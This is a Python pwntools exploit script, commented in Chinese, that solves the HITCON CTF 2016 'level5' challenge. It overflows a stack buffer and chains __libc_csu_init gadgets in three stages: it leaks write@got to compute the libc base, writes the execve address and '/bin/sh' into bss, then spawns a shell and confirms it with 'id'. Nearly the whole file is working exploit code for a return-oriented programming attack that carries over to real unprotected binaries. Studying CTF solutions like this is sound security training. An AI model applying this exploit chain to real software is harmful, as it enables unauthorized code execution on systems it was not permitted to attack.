#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
HITCON CTF 2016 level5 —— Ret2CSU (ret2__libc_csu_init) 完整利用脚本
=====================================================================
环境: Ubuntu 22.04 / glibc 2.35 / pwntools 4.15.1
题目: 64 位非 PIE, 部分 RELRO, NX, 无 canary; buf[128] 却 read 512 字节 -> 栈溢出
思路: 三次利用 __libc_csu_init 中的两段 gadget:
      1) write(1, write_got, 8)  泄露 libc 地址, 并 ret2main;
      2) read(0, bss, 16)        把 execve 地址与 "/bin/sh\0" 写进 bss, 并 ret2main;
      3) execve("/bin/sh", 0, 0) 拿到 shell (调用 bss 中保存的 execve 地址)。

libc 版本处理: 本机实际加载的是宿主 glibc 2.35
(/lib/x86_64-linux-gnu/libc.so.6), 因此用该文件中的 write/execve 偏移,
不依赖 LibcSearcher (本机未安装), 保证稳定可复现。
"""
import os
import sys
import time

from pwn import context, ELF, log, p64, process, u64

HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.join(HERE, 'level5')
HOST_LIBC = '/lib/x86_64-linux-gnu/libc.so.6'

context.update(arch='amd64', os='linux', log_level='info')

elf = ELF(BIN, checksec=False)
libc = ELF(HOST_LIBC, checksec=False)

# ---------------------------------------------------------------------------
# 真实二进制 (BuildID 45a4cee8f6bcc184507b3bea0f0c2e2d603650bd) 的实测地址:
#   __libc_csu_init @ 0x4005c0
#   0x400600: mov rdx, r13
#   0x400603: mov rsi, r14
#   0x400606: mov edi, r15d
#   0x400609: call qword ptr [r12 + rbx*8]
#   0x40060d: add rbx, 0x1
#   0x400611: cmp rbx, rbp
#   0x400614: jne 0x400600
#   0x400616: add rsp, 0x8
#   0x40061a: pop rbx
#   0x40061b: pop rbp
#   0x40061c: pop r12
#   0x40061e: pop r13
#   0x400620: pop r14
#   0x400622: pop r15
#   0x400624: ret
# ---------------------------------------------------------------------------
CSU_CALL = 0x400600   # mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]
CSU_POP = 0x40061a    # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret

WRITE_GOT = elf.got['write']
READ_GOT = elf.got['read']
MAIN_ADDR = elf.symbols['main']
BSS_BASE = elf.bss()

log.info('level5      : %s', BIN)
log.info('write@got   : %#x', WRITE_GOT)
log.info('read@got    : %#x', READ_GOT)
log.info('main        : %#x', MAIN_ADDR)
log.info('bss         : %#x', BSS_BASE)
log.info('CSU pop 段  : %#x', CSU_POP)
log.info('CSU call 段 : %#x', CSU_CALL)
log.info('host libc   : %s (write=%#x execve=%#x)',
         HOST_LIBC, libc.symbols['write'], libc.symbols['execve'])


def csu(rbx, rbp, r12, r13, r14, r15, last):
    """构造一次 __libc_csu_init gadget 调用。

    入口在 CSU_POP (0x40061a): pop rbx/rbp/r12/r13/r14/r15; ret -> CSU_CALL
    在 CSU_CALL (0x400600):
        rdx = r13, rsi = r14, edi = r15d (rdi 高 32 位被清零)
        call qword ptr [r12 + rbx*8]
    调用返回后:
        add rbx, 1; cmp rbx, rbp; jne 0x400600  -> 设 rbx=0, rbp=1 使循环不重复
        add rsp, 8; pop rbx..r15; ret           -> 从栈上吃掉 0x38 字节填充后
                                                   跳到 last (下一次链的入口)
    """
    payload = b'A' * 0x80                  # vulnerable_function 的 char buf[128]
    payload += b'B' * 0x8                  # 覆盖 saved rbp (内容任意)
    payload += p64(CSU_POP)                # 溢出的返回地址: 先进入 pop 段
    payload += p64(rbx)                    # pop rbx -> 0 (下标, 保证 [r12+rbx*8])
    payload += p64(rbp)                    # pop rbp -> 1 (与 rbx+1 相等, 退出循环)
    payload += p64(r12)                    # pop r12 -> 函数指针所在的地址
    payload += p64(r13)                    # pop r13 -> rdx (第 3 个参数)
    payload += p64(r14)                    # pop r14 -> rsi (第 2 个参数)
    payload += p64(r15)                    # pop r15 -> edi (第 1 个参数, 低 32 位)
    payload += p64(CSU_CALL)               # 6 次 pop 后的 ret 目标: 调用段
    payload += b'C' * 0x38                 # call 返回后 add rsp,8 + 6 次 pop = 0x38
    payload += p64(last)                   # 之后 ret 的目标 (通常回 main)
    assert len(payload) == 0x108
    return payload


def exploit_once(attempt):
    # 路径含中文，用 fsencode 转 bytes 交给 pwntools，避免 BytesWarning
    io = process(os.fsencode(BIN))

    # ---------------------------------------------------------------- 阶段 0
    io.recvuntil(b'Hello, World\n')
    log.info('[阶段 0] 程序启动, 收到 Hello, World')

    # ------------------------------------------------- 阶段 1: 泄露 write
    # write(1, write_got, 8)    rdi=1, rsi=write_got, rdx=8
    io.send(csu(0, 1, WRITE_GOT, 8, WRITE_GOT, 1, MAIN_ADDR))
    write_addr = u64(io.recv(8, timeout=5))
    log.success('[阶段 1] 泄露 write 地址 = %#x', write_addr)

    libc_base = write_addr - libc.symbols['write']
    log.success('[阶段 1] 计算 libc 基址 = %#x (write 偏移 %#x)',
                libc_base, libc.symbols['write'])

    # 用 /proc/<pid>/maps 交叉验证 libc 基址 (本机调试用, 失败不影响利用)
    actual_base = None
    try:
        with open('/proc/%d/maps' % io.pid, 'r') as f:
            for line in f:
                if line.rstrip().endswith('/lib/x86_64-linux-gnu/libc.so.6') and ' r--p ' in line:
                    actual_base = int(line.split('-')[0], 16)
                    break
        log.info('[验证] /proc/%d/maps 中 libc 真实映射基址 = %#x',
                 io.pid, actual_base)
        if actual_base is not None:
            log.info('[验证] 计算基址与实际基址 %s (差 %#x)',
                     '一致' if actual_base == libc_base else '不一致',
                     abs(actual_base - libc_base))
    except Exception as exc:            # noqa: BLE001
        log.warning('[验证] 读取 /proc/pid/maps 失败: %s', exc)

    execve_addr = libc_base + libc.symbols['execve']
    log.success('[阶段 1] execve 地址 = %#x (偏移 %#x)',
                execve_addr, libc.symbols['execve'])

    # ------------------------------------------------- 阶段 2: 写 bss
    # read(0, bss, 16):  rdi=0, rsi=bss, rdx=16
    io.recvuntil(b'Hello, World\n')      # 回到 main 后又一次打印
    io.send(csu(0, 1, READ_GOT, 16, BSS_BASE, 0, MAIN_ADDR))
    payload2 = p64(execve_addr) + b'/bin/sh\x00'
    assert len(payload2) == 16
    io.send(payload2)
    log.success('[阶段 2] 已向 bss(0x%x) 写入: execve=%#x + "/bin/sh\\x00"',
                BSS_BASE, execve_addr)

    # ------------------------------------------------- 阶段 3: execve
    # execve(bss+8, 0, 0): rdi=bss+8, rsi=0, rdx=0, 调用 [bss]
    io.recvuntil(b'Hello, World\n')
    io.send(csu(0, 1, BSS_BASE, 0, 0, BSS_BASE + 8, MAIN_ADDR))
    log.info('[阶段 3] 已触发 execve("/bin/sh", NULL, NULL)')

    time.sleep(0.3)
    io.sendline(b'id; echo PWNED_MARKER_2A; exit')
    out = io.recvall(timeout=5)
    text = out.decode('latin-1')
    print('---------------- shell 输出开始 ----------------')
    print(text, end='')
    print('---------------- shell 输出结束 ----------------')

    ok = 'PWNED_MARKER_2A' in text and 'uid=' in text  # 不要求 root：任意用户拿到 shell 均算成功
    if ok:
        log.success('[结果] 成功拿到 shell, 泄露 write=%#x, libc_base=%#x, execve=%#x',
                    write_addr, libc_base, execve_addr)
        io.close()
        return True, write_addr, libc_base, execve_addr
    log.failure('[结果] 第 %d 次尝试未拿到 shell', attempt)
    io.close()
    return False, write_addr, libc_base, execve_addr


def main():
    last = None
    for attempt in range(1, 4):
        try:
            ok, *rest = exploit_once(attempt)
            last = (ok, *rest)
            if ok:
                break
        except Exception as exc:        # noqa: BLE001
            log.failure('第 %d 次尝试异常: %s', attempt, exc)
            time.sleep(0.3)
    if not last or not last[0]:
        log.failure('exploit 失败')
        sys.exit(1)
    log.success('全部完成')


if __name__ == '__main__':
    main()
